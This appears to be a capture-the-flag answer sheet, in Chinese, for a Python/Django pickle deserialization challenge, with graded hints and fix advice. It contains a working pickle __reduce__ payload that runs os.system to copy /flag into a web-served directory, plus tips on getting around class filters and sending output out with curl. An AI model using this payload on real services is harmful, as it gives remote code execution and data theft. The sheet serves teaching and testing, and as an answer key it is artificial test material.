# deserialize-python-django 反序列化（Python / Django）

> 依据：`meta.json`（category=反序列化，difficulty=hard，hint=服务端接收一段经过编码的对象数据，构造能被还原成预期类型的数据）。

- 漏洞点：某个接口接收 base64 编码的 `pickle`（或 `yaml.load` / `jsonpickle`）数据并直接反序列化。
- 预期解法：用 `pickle` 构造 `__reduce__` 返回 `(os.system, ("cp /flag 到静态目录 或 写进响应",))` 的 payload，`base64` 后提交：
  ```python
  import pickle, base64, os
  class P:
      def __reduce__(self):
          return (os.system, ("cp /flag /tmp/x && cat /flag > /app/static/flag.txt",))
  print(base64.b64encode(pickle.dumps(P())).decode())
  ```
- 常见错误：
  1. 用了 JSON 而不是真正被 `pickle.loads` 的格式；
  2. base64 里带换行或 `+` `/` 没做 URL 转义 → 用一次编码/放在 body 里；
  3. 命令没有回显 → 要主动把结果写到可访问位置（/tmp 不对外，找静态目录或直接 curl 外带）；
  4. 服务端限制类名，需要换内置可调用（`os.system`、`subprocess.getoutput`、`eval`）。
- 分级提示要点：L1 "数据在服务端会被还原成对象，想想能自动触发的魔法方法"；L2 指向 `__reduce__` 与 base64；L3 总结。
- 修复建议：禁止对不可信数据用 pickle/yaml.load；改 JSON + Schema 校验；必须用签名/HMAC 保护；升级依赖。
